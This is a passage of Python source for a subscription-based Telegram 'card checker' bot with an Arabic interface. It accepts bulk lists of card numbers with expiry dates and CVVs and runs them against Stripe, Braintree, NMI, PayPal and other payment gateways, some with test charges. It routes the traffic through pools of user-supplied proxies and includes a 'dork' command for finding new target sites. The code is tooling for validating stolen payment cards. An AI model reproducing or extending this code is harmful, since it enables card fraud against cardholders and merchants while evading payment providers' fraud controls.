            logging.error(f"Error in confirm_delete_subscriber_action: {e}")
            bot.answer_callback_query(call.id, "حدث خطأ أثناء حذف المشترك!")

@bot.callback_query_handler(func=lambda call: call.data.startswith("message_sub_"))
def message_subscriber_prompt(call):
    if call.from_user.id == admin_id:
        try:
            user_id_to_message = int(call.data.split("_")[2])
            if admin_id not in admin_panel_state:
                 logging.error(f"Admin state not found for {admin_id} on message_sub prompt.")
                 bot.answer_callback_query(call.id, "خطأ في الحالة. الرجاء استخدام /admin مرة أخرى.")
                 return
            admin_panel_state[admin_id]["message_to_subscriber_context"] = {
                "user_id": user_id_to_message,
                "original_message_id": call.message.message_id,
                "chat_id": call.message.chat.id
            }
            reply_prompt_msg = bot.send_message(
                admin_id,
                f"✉️ الرجاء إدخال الرسالة التي تريد إرسالها للمستخدم <code>{user_id_to_message}</code>:",
                reply_markup=types.ForceReply(selective=True),
                parse_mode="HTML"
            )
            admin_panel_state[admin_id]["message_to_subscriber_context"]["reply_prompt_message_id"] = reply_prompt_msg.message_id
            bot.answer_callback_query(call.id)
        except (IndexError, ValueError) as e:
             logging.error(f"Error parsing message_sub callback data: {e}")
             bot.answer_callback_query(call.id, "خطأ في البيانات.")
        except Exception as e:
             logging.error(f"Error in message_subscriber_prompt: {e}")
             bot.answer_callback_query(call.id, "حدث خطأ أثناء تجهيز إرسال الرسالة.")

@bot.message_handler(func=lambda message:
    message.from_user.id == admin_id and
    message.reply_to_message and
    str(message.reply_to_message.from_user.id) == str(bot.get_me().id) and
    admin_panel_state.get(admin_id, {}).get("message_to_subscriber_context", {}).get("reply_prompt_message_id") == message.reply_to_message.message_id
)
def handle_subscriber_message_input(message):
    if message.from_user.id == admin_id:
        context = admin_panel_state.get(admin_id, {}).get("message_to_subscriber_context")
        if not context:
            bot.reply_to(message, "خطأ: لم يتم العثور على سياق مراسلة المستخدم.")
            return
        user_id = context["user_id"]
        try:
            bot.send_message(user_id, f"📢 رسالة من الأدمن:\n\n{message.text}")
            bot.reply_to(message, premium_emoji(f"✅ تم إرسال الرسالة إلى المستخدم <code>{user_id}</code> بنجاح."), parse_mode="HTML")
        except Exception as e:
            logging.error(f"Failed to send message to user {user_id} by admin {admin_id}: {e}")
            bot.reply_to(message, premium_emoji(f"❌ فشل إرسال الرسالة إلى المستخدم <code>{user_id}</code>. قد يكون حظر البوت."), parse_mode="HTML")
        finally:
            if admin_id in admin_panel_state and "message_to_subscriber_context" in admin_panel_state[admin_id]:
                del admin_panel_state[admin_id]["message_to_subscriber_context"]

@bot.callback_query_handler(func=lambda call: call.data == "broadcast_message")
def broadcast_message_prompt(call):
    if call.from_user.id == admin_id:
        try:
             if admin_id not in admin_panel_state:
                 logging.error(f"Admin state not found for {admin_id} on broadcast prompt.")
                 bot.answer_callback_query(call.id, "خطأ في الحالة. الرجاء استخدام /admin مرة أخرى.")
                 return
             admin_panel_state[admin_id]["broadcast_context"] = {
                "original_message_id": call.message.message_id,
                "chat_id": call.message.chat.id
            }
             reply_prompt_msg = bot.send_message(
                admin_id,
                "📢 الرجاء إدخال الرسالة الجماعية التي تريد إرسالها لجميع المشتركين النشطين:",
                reply_markup=types.ForceReply(selective=True)
            )
             admin_panel_state[admin_id]["broadcast_context"]["reply_prompt_message_id"] = reply_prompt_msg.message_id
             bot.answer_callback_query(call.id)
        except Exception as e:
             logging.error(f"Error in broadcast_message_prompt: {e}")
             bot.answer_callback_query(call.id, "حدث خطأ أثناء تجهيز الإذاعة.")

@bot.message_handler(func=lambda message:
    message.from_user.id == admin_id and
    message.reply_to_message and
    str(message.reply_to_message.from_user.id) == str(bot.get_me().id) and
    admin_panel_state.get(admin_id, {}).get("broadcast_context", {}).get("reply_prompt_message_id") == message.reply_to_message.message_id
)
def handle_broadcast_message_input(message):
    if message.from_user.id == admin_id:
        context = admin_panel_state.get(admin_id, {}).get("broadcast_context")
        if not context:
            bot.reply_to(message, "خطأ: لم يتم العثور على سياق الإذاعة.")
            return
        try:
            conn = sqlite3.connect('subscriptions.db')
            cursor = conn.cursor()
            cursor.execute('SELECT user_id FROM subscriptions WHERE expiry_time_mejor > datetime("now")')
            active_subscribers_ids = [row[0] for row in cursor.fetchall()]
            conn.close()
            if not active_subscribers_ids:
                bot.reply_to(message, "❌ لا يوجد مشتركين نشطين لإرسال الرسالة!")
                return
            broadcast_text = f"📢 إعلان من الأدمن (بوابة mejor):\n\n{message.text}"
            bot.reply_to(message, f"⏳ جاري إرسال الرسالة إلى {len(active_subscribers_ids)} مشترك نشط...")
            success, failed = 0, 0
            for user_id_bc in active_subscribers_ids:
                try:
                    bot.send_message(user_id_bc, broadcast_text)
                    success += 1
                except Exception as e_bc:
                    logging.warning(f"Broadcast failed for {user_id_bc}: {e_bc}")
                    failed += 1
                time.sleep(0.1)
            bot.send_message(
                admin_id,
                f"✅ تم إرسال الرسالة الجماعية!\nنجاح: {success}, فشل: {failed}"
            )
        except Exception as e:
            logging.error(f"Error in broadcast: {e}")
            bot.reply_to(message, "❌ حدث خطأ أثناء إرسال الرسالة الجماعية!")
        finally:
            if admin_id in admin_panel_state and "broadcast_context" in admin_panel_state[admin_id]:
                del admin_panel_state[admin_id]["broadcast_context"]

@bot.callback_query_handler(func=lambda call: call.data == "back_to_admin")
def back_to_admin_panel_handler(call):
    if call.from_user.id == admin_id:
        refresh_admin_panel(call)
        bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "_none_ignore_page" or call.data == "_u8_ignore" or call.data.startswith("_x_ignore"))
def ignore_callback(call):
    bot.answer_callback_query(call.id)
# ==================== Settings Menu ====================
settings_state = {}  # user_id -> {'mode': 'edit_email'|'edit_proxy', 'gateway': str}

GATEWAY_LABELS = {
    'stripe_3ds': '🔐 Stripe 3DS',
    'shopify': '🛍️ Shopify',
    'montana': '💰 Montana 1$',
    'adyen': '🏧 Adyen 13$',
    'stripe_auth': '💳 Stripe Auth',
    'stripe_charge': '💳 Stripe Charge 1$',
    'braintree': '🔵 Braintree Auth',
    'mejor_charge': '💸 mejor CHARGE 5$',
    'braintree_vbv': '🔐 Braintree VBV',
    'stripe_magazine': '💳 Stripe Magazine',
    'authnet': '💸 NMI $10',
    'braintree_1usd': '💸 Braintree $1 Charge',
    'stripe_2usd':    '💸 Stripe $2 Charge',
    'midasbuy':       '🎮 Midasbuy PUBG',
    'bt_612':         '🅿️ Braintree PayPal',
    'paypal_7usd':    '💸 PayPal $7 Charge',
}


def _build_settings_menu(user_id):
    email = get_user_email(user_id) or "غير محدد ❌"
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton(f"📧 الإيميل: {email}", callback_data="set_change_email", style="primary"),
        types.InlineKeyboardButton("🌐 إعدادات البروكسي لكل بوابة", callback_data="set_proxy_menu", style="primary"),
        types.InlineKeyboardButton("🔙 رجوع", callback_data="set_back_to_start", style="danger"),
    )
    return markup


def _settings_text(user_id):
    email = get_user_email(user_id) or "غير محدد"
    return premium_emoji(
        f"⚙️ <b>الإعدادات الشخصية</b>\n\n"
        f"📧 <b>الإيميل المحفوظ:</b> <code>{email}</code>\n\n"
        f"<i>الإيميل ده هيستخدم في Globalyo eSIM تلقائياً بدل ما البوت يسألك كل مرة.</i>\n\n"
        f"اختر من القائمة:"
    )


@bot.callback_query_handler(func=lambda call: call.data.startswith("settings_"))
def handle_settings_open(call):
    try:
        parts = call.data.split("_")
        if len(parts) >= 3:
            user_id_from_callback = int(parts[2])
            if call.from_user.id != user_id_from_callback:
                bot.answer_callback_query(call.id, "هذا الزر ليس لك!")
                return
    except Exception:
        pass

    user_id = call.from_user.id
    try:
        bot.edit_message_caption(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            caption=_settings_text(user_id),
            reply_markup=_build_settings_menu(user_id),
            parse_mode="HTML"
        )
        bot.answer_callback_query(call.id)
    except Exception as e:
        logging.warning(f"Settings open failed: {e}")
        try:
            bot.send_message(call.message.chat.id, _settings_text(user_id), reply_markup=_build_settings_menu(user_id), parse_mode="HTML")
            bot.answer_callback_query(call.id)
        except Exception as e2:
            logging.error(f"Settings fallback failed: {e2}")


@bot.callback_query_handler(func=lambda call: call.data == "set_back_to_start")
def handle_settings_back(call):
    try:
        animation_url = "https://t.me/wtf_ugh/7"
        markup = types.InlineKeyboardMarkup(row_width=1)
        user_id = call.from_user.id
        commands_button = types.InlineKeyboardButton("Commands List", callback_data=f'commands_{call.message.chat.id}_{user_id}', style="primary", icon_custom_emoji_id="5409048419211682843")
        settings_button = types.InlineKeyboardButton("⚙️ Settings", callback_data=f'settings_{call.message.chat.id}_{user_id}', style="primary", icon_custom_emoji_id="5226702984204797593")
        markup.add(commands_button)
        markup.add(settings_button)
        bot.edit_message_media(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            media=types.InputMediaAnimation(
                animation_url,
                caption=premium_emoji("<b>👋 Welcome to mejor Checker Bot!</b>\n\n<b>🚀 Your ultimate tool for fast and reliable card checking.</b>\n\n<b>💎 If you have not subscribed, contact the developer @WTF_Ughh to activate your subscription.</b>"),
                parse_mode="HTML"
            ),
            reply_markup=markup
        )
        bot.answer_callback_query(call.id)
    except Exception as e:
        logging.warning(f"Back to start failed: {e}")
        bot.answer_callback_query(call.id, "فشل الرجوع")


# ----- Email editing -----
@bot.callback_query_handler(func=lambda call: call.data == "set_change_email")
def handle_change_email(call):
    user_id = call.from_user.id
    current = get_user_email(user_id) or "غير محدد"
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("✏️ تعديل الإيميل", callback_data="set_email_edit", style="success"),
        types.InlineKeyboardButton("🗑️ حذف الإيميل", callback_data="set_email_delete", style="danger"),
    )
    markup.add(types.InlineKeyboardButton("🔙 رجوع", callback_data="set_back_to_settings", style="primary"))
    try:
        bot.edit_message_caption(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            caption=premium_emoji(f"📧 <b>إدارة الإيميل</b>\n\nالإيميل الحالي: <code>{current}</code>\n\nاختر:"),
            reply_markup=markup,
            parse_mode="HTML"
        )
        bot.answer_callback_query(call.id)
    except Exception:
        bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "set_back_to_settings")
def handle_back_to_settings(call):
    user_id = call.from_user.id
    try:
        bot.edit_message_caption(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            caption=_settings_text(user_id),
            reply_markup=_build_settings_menu(user_id),
            parse_mode="HTML"
        )
        bot.answer_callback_query(call.id)
    except Exception:
        bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "set_email_edit")
def handle_email_edit_prompt(call):
    user_id = call.from_user.id
    settings_state[user_id] = {'mode': 'edit_email'}
    prompt = bot.send_message(
        call.message.chat.id,
        premium_emoji("📧 أرسل الإيميل الجديد الآن (مثال: <code>name@gmail.com</code>):"),
        reply_markup=types.ForceReply(selective=True),
        parse_mode="HTML"
    )
    settings_state[user_id]['prompt_msg_id'] = prompt.message_id
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "set_email_delete")
def handle_email_delete(call):
    user_id = call.from_user.id
    clear_user_email(user_id)
    bot.answer_callback_query(call.id, "✅ تم حذف الإيميل")
    try:
        bot.edit_message_caption(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            caption=_settings_text(user_id),
            reply_markup=_build_settings_menu(user_id),
            parse_mode="HTML"
        )
    except Exception:
        pass


# ----- Proxy menu -----
@bot.callback_query_handler(func=lambda call: call.data == "set_proxy_menu")
def handle_proxy_menu(call):
    user_id = call.from_user.id
    is_admin = (user_id == admin_id)

    if is_admin:
        combined = get_admin_combined_proxies()
        own_proxies = _read_proxy_file('proxy.txt')
        user_files = 0
        if os.path.exists(USER_PROXIES_DIR):
            user_files = sum(1 for f in os.listdir(USER_PROXIES_DIR) if f.endswith('.txt'))
        status_text = (
            f"🔹 <b>بروكسياتك (proxy.txt):</b> {len(own_proxies)}\n"
            f"🔸 <b>ملفات المستخدمين:</b> {user_files}\n"
            f"✅ <b>الإجمالي الفعّال:</b> {len(combined)}\n"
        )
    else:
        my_proxies = get_user_proxies(user_id)
        status_text = f"📊 <b>عدد بروكسياتك:</b> {len(my_proxies)}\n"

    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("➕ إضافة / استبدال القائمة", callback_data="set_proxy_add", style="success"),
        types.InlineKeyboardButton("📋 عرض قائمتي", callback_data="set_proxy_view", style="primary"),
        types.InlineKeyboardButton("🗑️ حذف القائمة", callback_data="set_proxy_clear", style="danger"),
    )
    if is_admin:
        markup.add(
            types.InlineKeyboardButton(
                "🎛️ تحكم البروكسي لكل بوابة (Admin)",
                callback_data="admin_gw_menu",
                style="primary",
                icon_custom_emoji_id="5226702984204797593"
            )
        )
    markup.add(types.InlineKeyboardButton("🔙 رجوع", callback_data="set_back_to_settings", style="primary"))

    try:
        bot.edit_message_caption(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            caption=premium_emoji(
                f"🌐 <b>إعدادات البروكسي</b>\n\n"
                f"{status_text}\n"
                f"<i>هذه البروكسيات تستخدم في كل البوابات (Globalyo / Shopify / Montana / Adyen / Stripe).</i>\n\n"
                f"⚠️ <b>لازم يكون عندك بروكسيات عشان تقدر تفحص.</b>"
            ),
            reply_markup=markup,
            parse_mode="HTML"
        )
        bot.answer_callback_query(call.id)
    except Exception:
        bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "set_proxy_add")
def handle_proxy_add(call):
    user_id = call.from_user.id
    settings_state[user_id] = {'mode': 'edit_proxy'}
    bot.answer_callback_query(call.id)
    prompt = bot.send_message(
        call.message.chat.id,
        premium_emoji(
            "🌐 <b>أرسل قائمة البروكسيات</b>\n\n"
            "<b>الصيغ المدعومة (بروكسي في كل سطر):</b>\n"
            "<code>ip:port:user:pass</code>\n"
            "<code>user:pass@ip:port</code>\n"
            "<code>ip:port</code>\n\n"
            "💡 أرسلهم كـ رسالة نصية أو ارفع ملف .txt"
        ),
        parse_mode="HTML"
        # ← شيلت ForceReply
    )
    settings_state[user_id]['prompt_msg_id'] = prompt.message_id


def _auto_delete_msg(chat_id, message_id, seconds=15):
    """Schedule a message for deletion after N seconds."""
    def _cleanup():
        time.sleep(seconds)
        try:
            bot.delete_message(chat_id, message_id)
        except Exception:
            pass
    threading.Thread(target=_cleanup, daemon=True).start()


def _auto_delete_pair(chat_id, user_msg_id, bot_msg_id, seconds=8):
    """يحذف رسالة اليوزر + رد البوت بعد N ثانية (للـ ForceReply)."""
    def _cleanup():
        time.sleep(seconds)
        for mid in (user_msg_id, bot_msg_id):
            if mid:
                try:
                    bot.delete_message(chat_id, mid)
                except Exception:
                    pass
    threading.Thread(target=_cleanup, daemon=True).start()


@bot.callback_query_handler(func=lambda call: call.data == "set_proxy_view")
def handle_proxy_view(call):
    user_id = call.from_user.id
    if user_id == admin_id:
        proxies = get_admin_combined_proxies()
        title = "كل البروكسيات (أنت + كل المستخدمين)"
    else:
        proxies = get_user_proxies(user_id)
        title = "بروكسياتك"

    if not proxies:
        bot.answer_callback_query(call.id, "القائمة فاضية.", show_alert=True)
        return

    chat_id = call.message.chat.id

    # لو الملف كبير، ابعته كملف
    if len(proxies) > 40:
        try:
            fname = f"proxies_{user_id}.txt"
            with open(fname, 'w', encoding='utf-8') as f:
                f.write("\n".join(proxies))
            with open(fname, 'rb') as f:
                sent = bot.send_document(
                    chat_id, f,
                    caption=f"📋 {title} — {len(proxies)} بروكسي\n⏳ سيتم حذفها بعد 15 ثانية"
                )
            os.remove(fname)
            _auto_delete_msg(chat_id, sent.message_id, 15)
        except Exception:
            pass
    else:
        # اعرض أول 40 بروكسي في رسالة
        preview = "\n".join(proxies[:40])
        footer = f"\n\n... و {len(proxies) - 40} إضافي" if len(proxies) > 40 else ""
        text = (
            f"📋 <b>{title}</b> — {len(proxies)} بروكسي\n"
            f"<i>⏳ سيتم حذف الرسالة بعد 15 ثانية</i>\n\n"
            f"<code>{preview}</code>{footer}"
        )
        try:
            sent = bot.send_message(chat_id, text, parse_mode="HTML")
            _auto_delete_msg(chat_id, sent.message_id, 15)
        except Exception:
            pass
    bot.answer_callback_query(call.id)

# ─────────────────────────────────────────────
# Admin per-gateway proxy toggle
# ─────────────────────────────────────────────
@bot.callback_query_handler(func=lambda call: call.data == "admin_gw_menu")
def handle_admin_gw_menu(call):
    uid = call.from_user.id

    markup = types.InlineKeyboardMarkup(row_width=1)
    for key, label in GATEWAY_LABELS.items():
        use_proxy, _ = get_user_proxy_setting(uid, key)
        if use_proxy is True:
            status = "🟢 Proxy"
        elif use_proxy is False:
            status = "🔴 Direct"
        else:
            status = "🔴 Direct (def)" if key == 'stripe_magazine' else "🟢 Proxy (def)"
        markup.add(types.InlineKeyboardButton(f"{label}  —  {status}", callback_data=f"gw_toggle_{key}"))
    markup.add(types.InlineKeyboardButton("🔙 رجوع", callback_data="set_proxy_menu", style="primary"))

    try:
        bot.edit_message_caption(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            caption=premium_emoji(
                "🎛️ <b>Proxy per Gateway</b>\n\n"
                "🟢 <b>Proxy</b> — use the proxy pool\n"
                "🔴 <b>Direct</b> — direct connection (no proxy)\n\n"
                "<i>Tap a gateway to toggle Direct / Proxy</i>"
            ),
            reply_markup=markup,
            parse_mode="HTML"
        )
        bot.answer_callback_query(call.id)
    except Exception:
        bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data.startswith("gw_toggle_"))
def handle_gw_toggle(call):
    uid = call.from_user.id
    gateway = call.data.split("gw_toggle_", 1)[1]

    if gateway not in GATEWAY_LABELS:
        bot.answer_callback_query(call.id, "❌ Unknown gateway")
        return

    use_proxy, _ = get_user_proxy_setting(uid, gateway)

    # دورة: None → False (Direct) → True (Proxy) → None (default)
    if use_proxy is None:
        set_user_proxy_setting(uid, gateway, False, "")
        new_status = "🔴 Direct"
    elif use_proxy is False:
        set_user_proxy_setting(uid, gateway, True, "")
        new_status = "🟢 Proxy (forced)"
    else:  # True
        clear_user_proxy_setting(uid, gateway)
        new_status = "⚪ Default"

    markup = types.InlineKeyboardMarkup(row_width=1)
    for key, label in GATEWAY_LABELS.items():
        up, _ = get_user_proxy_setting(uid, key)
        if up is True:
            status = "🟢 Proxy"
        elif up is False:
            status = "🔴 Direct"
        else:
            status = "🔴 Direct (def)" if key == 'stripe_magazine' else "🟢 Proxy (def)"
        markup.add(types.InlineKeyboardButton(f"{label}  —  {status}", callback_data=f"gw_toggle_{key}"))
    markup.add(types.InlineKeyboardButton("🔙 رجوع", callback_data="set_proxy_menu", style="primary"))

    try:
        bot.edit_message_reply_markup(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            reply_markup=markup
        )
    except Exception:
        pass

    bot.answer_callback_query(call.id, f"{GATEWAY_LABELS[gateway]} → {new_status}")


@bot.callback_query_handler(func=lambda call: call.data == "set_proxy_clear")
def handle_proxy_clear(call):
    user_id = call.from_user.id
    if user_id == admin_id:
        # الأدمن: احذف proxy.txt بس (مش ملفات المستخدمين)
        markup = types.InlineKeyboardMarkup()
        markup.add(
            types.InlineKeyboardButton("✅ حذف proxy.txt", callback_data="set_proxy_clear_confirm", style="danger"),
            types.InlineKeyboardButton("❌ إلغاء", callback_data="set_proxy_menu", style="primary"),
        )
        try:
            bot.edit_message_caption(
                chat_id=call.message.chat.id,
                message_id=call.message.message_id,
                caption=premium_emoji("⚠️ <b>هل تريد حذف proxy.txt الخاص بك؟</b>\n\n(بروكسيات المستخدمين مش هتتأثر)"),
                reply_markup=markup,
                parse_mode="HTML"
            )
        except Exception:
            pass
    else:
        clear_user_proxies(user_id)
        bot.answer_callback_query(call.id, "🗑 تم حذف قائمتك")
        handle_proxy_menu(call)


@bot.callback_query_handler(func=lambda call: call.data == "set_proxy_clear_confirm")
def handle_proxy_clear_confirm(call):
    if call.from_user.id != admin_id:
        return
    try:
        with open('proxy.txt', 'w') as f:
            f.write("")
        bot.answer_callback_query(call.id, "✅ تم حذف proxy.txt")
        handle_proxy_menu(call)
    except Exception as e:
        bot.answer_callback_query(call.id, f"❌ فشل: {e}")


# ----- Text input handler for email + proxies -----
@bot.message_handler(func=lambda m:
    m.from_user.id in settings_state and
    settings_state.get(m.from_user.id, {}).get('mode') in ('edit_email', 'edit_proxy') and
    m.text and not m.text.startswith('/')
)
def handle_settings_text_input(message):
    user_id = message.from_user.id
    state = settings_state.get(user_id, {})
    mode = state.get('mode')

    print(f"[Settings Handler] user={user_id} mode={mode} text={message.text[:50]}")

    if mode == 'edit_email':
        email = message.text.strip()
        if not re.match(r'^[\w\.\-\+]+@[\w\.\-]+\.\w+$', email):
            bot.reply_to(
                message,
                premium_emoji("❌ إيميل غير صالح. جرّب تاني (مثال: <code>name@gmail.com</code>)"),
                parse_mode="HTML"
            )
            return

        # نحفظ في الـ DB
        try:
            set_user_email(user_id, email)
            print(f"[Settings Handler] ✅ Saved email for {user_id}: {email}")
        except Exception as e:
            print(f"[Settings Handler] ❌ Failed to save: {e}")
            bot.reply_to(message, premium_emoji(f"❌ فشل الحفظ: {str(e)[:100]}"))
            return

        # نمسح الحالة
        settings_state.pop(user_id, None)

        # نأكد للمستخدم
        bot.reply_to(
            message,
            premium_emoji(
                f"✅ <b>تم حفظ الإيميل:</b> <code>{email}</code>\n\n"
                f"هيستخدم تلقائياً في Globalyo وكل البوابات."
            ),
            parse_mode="HTML"
        )

        # ✨ نحدّث شاشة الإعدادات
        try:
            markup = _build_settings_menu(user_id)
            bot.send_message(
                message.chat.id,
                premium_emoji("⚙️ <b>الإعدادات المحدّثة</b>\n\nاختر من القائمة:"),
                reply_markup=markup,
                parse_mode="HTML"
            )
        except Exception as e:
            print(f"[Settings Handler] Failed to send updated menu: {e}")

    elif mode == 'edit_proxy':
        # Delete the prompt message ("أرسل قائمة البروكسيات")
        try:
            prompt_id = state.get('prompt_msg_id')
            if prompt_id:
                bot.delete_message(message.chat.id, prompt_id)
        except Exception:
            pass

        lines = [l.strip() for l in message.text.splitlines() if l.strip()]
        if not lines:
            bot.reply_to(message, premium_emoji("❌ ما فيش بروكسيات في الرسالة."))
            return
        if user_id == admin_id:
            # الأدمن: نضيف لـ proxy.txt (append + de-dup)
            existing = _read_proxy_file('proxy.txt')
            merged = list(dict.fromkeys(existing + lines))
            with open('proxy.txt', 'w', encoding='utf-8') as f:
                f.write("\n".join(merged))
            added = len(merged) - len(existing)
            total = len(merged)
            bot.reply_to(
                message,
                premium_emoji(
                    f"✅ <b>تم إضافة {added} بروكسي جديد (المجموع: {total})</b>\n"
                    f"📁 الملف: <code>proxy.txt</code>"
                ),
                parse_mode="HTML"
            )
        else:
            added = save_user_proxies(user_id, "\n".join(lines))
            bot.reply_to(
                message,
                premium_emoji(
                    f"✅ <b>تم حفظ {added} بروكسي بنجاح</b>\n"
                    f"📁 ملفك: <code>user_proxies/{user_id}.txt</code>\n\n"
                    f"هيتم استخدامهم في كل البوابات."
                ),
                parse_mode="HTML"
            )
        settings_state.pop(user_id, None)

@bot.callback_query_handler(func=lambda call: call.data.startswith("vbv_filter:"))
def handle_vbv_filter(call):
    try:
        parts = call.data.split(":", 3)
        filter_type = parts[1].upper()
        target_user = int(parts[2])
        temp_key = parts[3]
    except Exception:
        bot.answer_callback_query(call.id, "❌ Invalid data")
        return

    if call.from_user.id != target_user:
        bot.answer_callback_query(call.id, "❌ هذا الزر ليس لك!")
        return

    if not hasattr(bot, 'vbv_pending') or temp_key not in bot.vbv_pending:
        bot.answer_callback_query(call.id, "انتهت صلاحية الطلب. ارفع الملف تاني.", show_alert=True)
        return

    data = bot.vbv_pending.pop(temp_key)
    cards = data['cards']
    chat_id = data['chat_id']

    if is_user_busy(target_user):
        bot.answer_callback_query(call.id, "❌ لديك فحص نشط بالفعل", show_alert=True)
        return

    checker = BraintreeChecker(
        bot, target_user, data['message'],
        gateway_func=braintree_vbv,
        gateway_key='braintree_vbv',
        vbv_filter=filter_type
    )
    register_checker(target_user, checker)

    try:
        bot.edit_message_reply_markup(chat_id, call.message.message_id, reply_markup=None)
    except Exception:
        pass

    bot.send_message(
        chat_id,
        premium_emoji(
            f"🚀 <b>Starting Braintree VBV ({filter_type} only)</b>\n"
            f"📁 Cards: <b>{len(cards)}</b>"
        ),
        parse_mode='HTML'
    )

    t = threading.Thread(target=checker.run, args=(cards,))
    t.daemon = True
    t.start()
    bot.answer_callback_query(call.id, f"✅ {filter_type}")

@bot.callback_query_handler(func=lambda call: call.data.startswith("stripe_choice:"))
def handle_stripe_choice(call):
    try:
        parts = call.data.split(":", 3)
        choice = parts[1]                 # multi أو mag
        target_user = int(parts[2])
        temp_key = parts[3]
    except Exception:
        bot.answer_callback_query(call.id, "❌ Invalid data")
        return

    if call.from_user.id != target_user:
        bot.answer_callback_query(call.id, "❌ هذا الزر ليس لك!")
        return

    if not hasattr(bot, 'stripe_choice_pending') or temp_key not in bot.stripe_choice_pending:
        bot.answer_callback_query(call.id, "انتهت صلاحية الطلب. ارفع الملف تاني.", show_alert=True)
        return

    data = bot.stripe_choice_pending.pop(temp_key)
    cards = data['cards']
    chat_id = data['chat_id']
    message = data['message']

    if is_user_busy(target_user):
        bot.answer_callback_query(call.id, "❌ لديك فحص نشط بالفعل", show_alert=True)
        return

    if choice == 'mag':
        checker = StripeChecker(
            bot, target_user, message,
            gateway_func=mejorstripe_mag,
            gateway_key='stripe_magazine'
        )
        label = "Magazine فقط"
    else:
        checker = StripeChecker(bot, target_user, message)
        label = "4 بوابات (عشوائي)"

    register_checker(target_user, checker)

    try:
        bot.edit_message_reply_markup(chat_id, call.message.message_id, reply_markup=None)
    except Exception:
        pass

    bot.send_message(
        chat_id,
        premium_emoji(
            f"🚀 <b>Starting Stripe Auth — {label}</b>\n"
            f"📁 Cards: <b>{len(cards)}</b>"
        ),
        parse_mode='HTML'
    )

    t = threading.Thread(target=checker.run, args=(cards,))
    t.daemon = True
    t.start()
    bot.answer_callback_query(call.id, f"✅ {label}")
@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/stt') or m.text.startswith('.stt')))
def stripe_magazine_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return
        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1:
                input_text = parts[1].strip()
        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji(
                "❌ Usage: <code>/stt cc|mm|yy|cvv</code>"
            ), parse_mode='HTML')
            return
        if len(cards_to_check) > 10000:
            cards_to_check = cards_to_check[:10000]
        checker = StripeChecker(
            bot, user_id, message,
            gateway_func=mejorstripe_mag,
            gateway_key='stripe_magazine'
        )
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(
            f"Received {len(cards_to_check)} cards. Starting Stripe Magazine Auth..."
        ))
        t = threading.Thread(target=checker.run, args=(cards_to_check,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)
@bot.message_handler(commands=["nmi", "at"])
def authnet_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return

        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1:
                input_text = parts[1].strip()

        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji(
                "❌ Usage: <code>/nmi cc|mm|yy|cvv</code>\n"
                "أو ارد على رسالة فيها كروت / ملف .txt."
            ), parse_mode='HTML')
            return
        if len(cards_to_check) > 10000:
            cards_to_check = cards_to_check[:10000]

        checker = BraintreeChecker(
            bot, user_id, message,
            gateway_func=nmi_charge,
            gateway_key='authnet'
        )
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(
            f"Received {len(cards_to_check)} cards. Starting NMI $10 💸..."
        ))
        t = threading.Thread(target=checker.run, args=(cards_to_check,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)
# ═══════════════════════════════════════════════════════════════
# DORK / GATE — خط إنتاج اكتشاف مواقع جديدة
# ═══════════════════════════════════════════════════════════════

@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/dork') or m.text.startswith('.dork')))
def cmd_dork(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return
